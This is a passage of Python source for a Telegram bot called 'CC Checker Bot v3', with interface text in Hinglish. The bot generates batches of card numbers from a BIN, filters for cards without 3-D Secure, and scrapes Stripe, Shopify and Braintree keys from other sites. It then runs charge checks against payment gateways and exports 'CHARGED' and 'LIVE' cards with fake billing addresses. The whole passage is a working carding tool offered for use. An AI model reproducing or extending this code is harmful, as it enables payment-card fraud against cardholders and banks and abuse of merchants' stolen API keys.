        "❌ DEAD    — Declined / invalid\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        "Neeche se option choose karo 👇"
    )
    if update.message:
        await update.message.reply_text(text, parse_mode="Markdown", reply_markup=main_menu())
    else:
        await update.callback_query.edit_message_text(text, parse_mode="Markdown", reply_markup=main_menu())

# ─── Button Handler ───────────────────────────────────────────────
async def button_handler(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q   = update.callback_query
    uid = q.from_user.id
    await q.answer()

    if q.data == "menu_main":
        user_state.pop(uid, None)
        await q.edit_message_text(
            "👾 *CC Checker Bot v3*\n━━━━━━━━━━━━━━━━━━━━━\nNeeche se option choose karo 👇",
            parse_mode="Markdown", reply_markup=main_menu(),
        )

    elif q.data == "menu_chk":
        user_state[uid] = "awaiting_chk"
        await q.edit_message_text(
            "🔍 *Check CC*\n\n`CC|MM|YY|CVV`\n\n"
            "✅ Luhn check\n✅ BIN info + VBV/3DS detection\n"
            "✅ Stripe SK/PK + Shopify + Braintree\n✅ Fake billing address",
            parse_mode="Markdown", reply_markup=back_kb(),
        )

    elif q.data == "menu_bulk":
        user_state[uid] = "awaiting_bulk"
        await q.edit_message_text(
            "📋 *Bulk Check* — har line ek card:\n\n"
            "`4111111111111111|12|26|123`\n`5500005555555559|11|27|456`\n\n"
            "Max 50 cards. Result mein CHARGED / LIVE / 3DS / DEAD breakdown dega 👇",
            parse_mode="Markdown", reply_markup=back_kb(),
        )

    elif q.data == "menu_gen":
        user_state[uid] = "awaiting_gen"
        await q.edit_message_text(
            "⚙️ *Generate BIN*\n\nBIN bhejo (min 6 digits):\n`414720`\n\n"
            "1000 cards generate → Luhn filter → non-VBV filter → gateway check → file",
            parse_mode="Markdown", reply_markup=back_kb(),
        )

    elif q.data == "menu_auto":
        user_state[uid] = "awaiting_auto"
        await q.edit_message_text(
            "🤖 *Auto Mode*\n\nBIN bhejo — full pipeline:\n"
            "1️⃣ 1000 CCs generate\n2️⃣ Luhn check\n3️⃣ Non-VBV filter\n"
            "4️⃣ Auto-scrape Stripe SK/PK + Shopify\n5️⃣ Charge check\n"
            "6️⃣ File — CHARGED + LIVE separated",
            parse_mode="Markdown", reply_markup=back_kb(),
        )

    elif q.data == "menu_scrape":
        await q.edit_message_text("🔄 *Scrape Keys*\n\nScraping...", parse_mode="Markdown")
        prog_msg = await q.message.reply_text("🔑 Shuru...")
        result   = await scrape_all_gateways(SCRAPE_TARGETS_DEFAULT + SCRAPE_TARGETS_EXTRA, progress_msg=prog_msg)
        keys     = result["keys"]

        key_lines = []
        for gw_id in GATEWAY_KEY_PATTERNS:
            if gw_id in keys:
                key_lines.append(f"✅ `{gw_id:<16}` → `{keys[gw_id][:25]}...`")
            else:
                key_lines.append(f"❌ `{gw_id:<16}` → Not found")
        await prog_msg.edit_text(
            f"🔑 *Scrape Result*\n\nSites: `{result['tried']}`\n\n" + "\n".join(key_lines),
            parse_mode="Markdown", reply_markup=main_menu(),
        )

    elif q.data == "menu_help":
        await q.edit_message_text(
            "ℹ️ *Help*\n━━━━━━━━━━━━━━━━━━━━━\n"
            "🔍 *Check CC* — single card, full info\n"
            "📋 *Bulk* — multi-card, 1-by-1\n"
            "⚙️ *Generate* — BIN se 1000 CCs, filtered + file\n"
            "🤖 *Auto* — full pipeline, file with tiers\n"
            "🔄 *Scrape* — manually refresh all gateway keys\n"
            "━━━━━━━━━━━━━━━━━━━━━\n"
            "**Result tiers:**\n"
            "💚 `CHARGED`      — $1 auth passed\n"
            "✅ `LIVE`         — tokenized OK\n"
            "🔵 `REQUIRES_3DS` — 3DS triggered\n"
            "❌ `DEAD`         — invalid/expired\n"
            "⚠️ `UNKNOWN`      — ambiguous",
            parse_mode="Markdown", reply_markup=back_kb(),
        )

# ─── Message Router ───────────────────────────────────────────────
async def message_router(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid   = update.effective_user.id
    text  = update.message.text.strip()
    state = user_state.get(uid)

    if state == "awaiting_chk":
        user_state.pop(uid, None)
        await do_check(update, text)
    elif state == "awaiting_bulk":
        user_state.pop(uid, None)
        await do_bulk_check(update, text)
    elif state in ("awaiting_gen","awaiting_auto"):
        user_state.pop(uid, None)
        await do_gen(update, text)
    else:
        cards = parse_bulk_cc_input(text)
        if len(cards) > 1:
            await do_bulk_check(update, text)
        elif len(cards) == 1:
            await do_check(update, text)
        else:
            await update.message.reply_text("❓ /start bhejo.", reply_markup=main_menu())

# ─── Check Single CC ──────────────────────────────────────────────
async def do_check(update: Update, text: str):
    parsed = parse_cc_input(text)
    if not parsed:
        await update.message.reply_text("❌ Format: `CC|MM|YY|CVV`", parse_mode="Markdown")
        return

    msg = await update.message.reply_text("🔍 Checking...", parse_mode="Markdown")

    luhn     = luhn_check(parsed["card"])
    bin_data = await bin_lookup(parsed["card"])

    if not any(v for v in cached_keys.values() if v):
        await msg.edit_text("🔑 Gateway keys dhundh raha hun...", parse_mode="Markdown")
        await scrape_all_gateways(SCRAPE_TARGETS_DEFAULT)

    await msg.edit_text("🌐 Gateway checks (Stripe SK+PK / Shopify / Braintree)...", parse_mode="Markdown")
    gw_result = await run_all_gateways(parsed)

    country_code = bin_data.get("country",{}).get("alpha2","US")
    addr = fake_address(country_code)

    result = build_result(parsed, luhn, bin_data, gw_result=gw_result, addr=addr)
    await msg.edit_text(result, parse_mode="Markdown", reply_markup=main_menu())

# ─── Bulk Check ───────────────────────────────────────────────────
async def do_bulk_check(update: Update, text: str):
    cards = parse_bulk_cc_input(text)
    if not cards:
        await update.message.reply_text("❌ No valid cards. Format: `CC|MM|YY|CVV`", parse_mode="Markdown")
        return
    if len(cards) > 50:
        await update.message.reply_text(f"⚠️ Max 50 — checking first 50 of {len(cards)}", parse_mode="Markdown")
        cards = cards[:50]

    header_msg = await update.message.reply_text(
        f"📋 *Bulk Check* — `{len(cards)}` cards\nPreparing...",
        parse_mode="Markdown",
    )

    if not any(v for v in cached_keys.values() if v):
        await header_msg.edit_text(
            f"📋 *Bulk Check* — `{len(cards)}` cards\n🔑 Scraping gateway keys...",
            parse_mode="Markdown",
        )
        await scrape_all_gateways(SCRAPE_TARGETS_DEFAULT)

    await header_msg.edit_text(
        f"📋 *Bulk Check* — `{len(cards)}` cards\nProcessing... 👇",
        parse_mode="Markdown",
    )

    tiers = {"CHARGED": [], "LIVE": [], "REQUIRES_3DS": [], "DEAD": [], "UNKNOWN": []}

    for idx, parsed in enumerate(cards, 1):
        luhn      = luhn_check(parsed["card"])
        bin_data  = await bin_lookup(parsed["card"])
        gw_result = await run_all_gateways(parsed)

        tier = gw_result["best_tier"]
        tiers.get(tier, tiers["UNKNOWN"]).append(parsed["card"])

        country_code = bin_data.get("country",{}).get("alpha2","US")
        addr         = fake_address(country_code)
        result_text  = (
            f"[{idx}/{len(cards)}] "
            + build_result(parsed, luhn, bin_data, gw_result=gw_result, addr=addr)
        )
        await update.message.reply_text(result_text, parse_mode="Markdown")

        if idx < len(cards):
            await asyncio.sleep(0.5)

    # summary
    summary_lines = ["📊 *Bulk Summary*\n"]
    for tier_name, icon in [("CHARGED","💚"),("LIVE","✅"),("REQUIRES_3DS","🔵"),("DEAD","❌"),("UNKNOWN","⚠️")]:
        count = len(tiers[tier_name])
        summary_lines.append(f"{icon} `{tier_name:<14}` → `{count}`")
    summary_lines.append(f"\n**Total:** `{len(cards)}`")

    await update.message.reply_text(
        "\n".join(summary_lines), parse_mode="Markdown", reply_markup=main_menu()
    )

# ─── Generate + Full Pipeline ─────────────────────────────────────
async def do_gen(update: Update, raw_bin: str):
    if not raw_bin.isdigit() or len(raw_bin) < 6:
        await update.message.reply_text("❌ BIN min 6 digits ka hona chahiye.")
        return

    msg = await update.message.reply_text(
        f"1️⃣ BIN `{raw_bin}` se 1000 CCs generate...", parse_mode="Markdown"
    )
    batch = generate_batch(raw_bin, 1000)

    await msg.edit_text("2️⃣ Luhn check...", parse_mode="Markdown")
    luhn_valid = [c for c in batch if luhn_check(c["card"])]

    await msg.edit_text("3️⃣ BIN lookup + VBV/3DS filter...", parse_mode="Markdown")
    bin_data   = await bin_lookup(raw_bin)
    vbv_status = check_vbv(raw_bin + "0"*10, bin_data)

    scheme       = bin_data.get("scheme","?").upper()
    card_type    = bin_data.get("type","?").capitalize()
    bank_name    = bin_data.get("bank",{}).get("name","?")
    country_name = bin_data.get("country",{}).get("name","?")
    country_flag = bin_data.get("country",{}).get("emoji","")
    country_code = bin_data.get("country",{}).get("alpha2","US")

    if vbv_status == "vbv":
        await msg.edit_text(
            f"🔴 BIN `{raw_bin}` VBV/3DS hai.\n"
            f"Non-VBV BIN use karo — pipeline stopped.",
            parse_mode="Markdown", reply_markup=main_menu(),
        )
        return

    non_vbv = luhn_valid

    # Step 4 — scrape keys
    await msg.edit_text("4️⃣ Gateway keys scraping (Stripe SK/PK + Shopify)...", parse_mode="Markdown")
    if not any(v for v in cached_keys.values() if v):
        await scrape_all_gateways(SCRAPE_TARGETS_DEFAULT, progress_msg=msg)

    keys_found = [gw for gw, v in cached_keys.items() if v]
    key_status = f"✅ `{'`, `'.join(keys_found)}`" if keys_found else "❌ Nahi mili"

    # Step 5 — gateway check
    charged_cards   = []
    live_cards      = []
    three_ds_cards  = []

    await msg.edit_text(
        f"5️⃣ Gateway checking `{len(non_vbv)}` cards...\n"
        f"Keys: {key_status}",
        parse_mode="Markdown",
    )

    semaphore = asyncio.Semaphore(8)

    async def check_one(card: dict):
        async with semaphore:
            gw = await run_all_gateways(card)
            tier = gw["best_tier"]
            if tier == "CHARGED":
                charged_cards.append({**card, "gw_text": gw["text"]})
            elif tier == "LIVE":
                live_cards.append({**card, "gw_text": gw["text"]})
            elif tier == "REQUIRES_3DS":
                three_ds_cards.append({**card, "gw_text": gw["text"]})
            await asyncio.sleep(0.1)

    tasks      = [check_one(c) for c in non_vbv]
    chunk_size = 40
    for i in range(0, len(tasks), chunk_size):
        await asyncio.gather(*tasks[i:i+chunk_size])
        try:
            await msg.edit_text(
                f"5️⃣ Gateway checking...\n"
                f"`{min(i+chunk_size, len(tasks))}/{len(tasks)}` done\n"
                f"💚 Charged: `{len(charged_cards)}` | ✅ Live: `{len(live_cards)}` | 🔵 3DS: `{len(three_ds_cards)}`",
                parse_mode="Markdown",
            )
        except Exception:
            pass

    # Build output file — 3 sections
    def _card_line(c: dict) -> str:
        addr = fake_address(country_code)
        return (
            f"{c['card']}|{c['month']}|{c['year']}|{c['cvv']}"
            f"|{addr['name']}|{addr['address']}|{addr['city']}|{addr['state']}|{addr['zip']}|{addr['phone']}"
        )

    file_lines = [
        f"# BIN: {raw_bin} | {scheme} | {card_type}",
        f"# {bank_name} | {country_flag} {country_name}",
        f"# VBV Status: {vbv_label(vbv_status)}",
        f"# Generated: {len(batch)} | Luhn valid: {len(luhn_valid)} | Non-VBV: {len(non_vbv)}",
        f"# CHARGED: {len(charged_cards)} | LIVE: {len(live_cards)} | 3DS: {len(three_ds_cards)}",
        f"# Format: CC|MM|YY|CVV|NAME|ADDRESS|CITY|STATE|ZIP|PHONE",
        "",
        "# ─── 💚 CHARGED ───────────────────────────────────────",
    ]
    for c in charged_cards:
        file_lines.append(_card_line(c))

    file_lines += [
        "",
        "# ─── ✅ LIVE (Non-VBV) ────────────────────────────────",
    ]
    for c in live_cards:
        file_lines.append(_card_line(c))

    file_lines += [
        "",
        "# ─── 🔵 REQUIRES 3DS ─────────────────────────────────",
    ]
    for c in three_ds_cards:
        file_lines.append(_card_line(c))

    file_obj      = BytesIO("\n".join(file_lines).encode())
    file_obj.name = f"results_{raw_bin}.txt"

    summary = (
        f"✅ *Done! BIN `{raw_bin}`*\n\n"
        f"💳 {scheme} | {card_type}\n"
        f"🏦 {bank_name}\n"
        f"🌍 {country_flag} {country_name}\n"
        f"🛡 {vbv_label(vbv_status)}\n\n"
        f"🔑 Keys: {key_status}\n\n"
        f"📊 *Results:*\n"
        f"Generated:  `{len(batch)}`\n"
        f"Non-VBV:    `{len(non_vbv)}`\n"
        f"💚 Charged:  `{len(charged_cards)}`\n"
        f"✅ Live:     `{len(live_cards)}`\n"
        f"🔵 3DS:      `{len(three_ds_cards)}`"
    )

    await msg.delete()
    await update.message.reply_text(summary, parse_mode="Markdown", reply_markup=main_menu())
    await update.message.reply_document(
        document=file_obj,
        filename=f"results_{raw_bin}.txt",
        caption=(
            f"💚 {len(charged_cards)} charged | ✅ {len(live_cards)} live | "
            f"🔵 {len(three_ds_cards)} 3DS | BIN: {raw_bin}"
        ),
    )

# ─── Commands ─────────────────────────────────────────────────────
async def cmd_chk(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    text = " ".join(ctx.args).strip() if ctx.args else ""
    if text:
        await do_check(update, text)
    else:
        user_state[update.effective_user.id] = "awaiting_chk"
        await update.message.reply_text("🔍 Card bhejo:", reply_markup=back_kb())

async def cmd_bulk(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    text = " ".join(ctx.args).strip() if ctx.args else ""
    if text:
        await do_bulk_check(update, text)
    else:
        user_state[update.effective_user.id] = "awaiting_bulk"
        await update.message.reply_text("📋 Multiple cards bhejo:", reply_markup=back_kb())

async def cmd_gen(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    raw_bin = ctx.args[0].strip() if ctx.args else ""
    if raw_bin:
        await do_gen(update, raw_bin)
    else:
        user_state[update.effective_user.id] = "awaiting_gen"
        await update.message.reply_text("⚙️ BIN bhejo:", reply_markup=back_kb())

async def cmd_auto(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    raw_bin = ctx.args[0].strip() if ctx.args else ""
    if raw_bin:
        await do_gen(update, raw_bin)
    else:
        user_state[update.effective_user.id] = "awaiting_auto"
        await update.message.reply_text("🤖 BIN bhejo:", reply_markup=back_kb())

# ─── Main ─────────────────────────────────────────────────────────
def main():
    app = ApplicationBuilder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("help",  start))
    app.add_handler(CommandHandler("chk",   cmd_chk))
    app.add_handler(CommandHandler("bulk",  cmd_bulk))
    app.add_handler(CommandHandler("gen",   cmd_gen))
    app.add_handler(CommandHandler("auto",  cmd_auto))
    app.add_handler(CallbackQueryHandler(button_handler))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, message_router))
    print("Bot running — v3")
    app.run_polling()

if __name__ == "__main__":
    main()
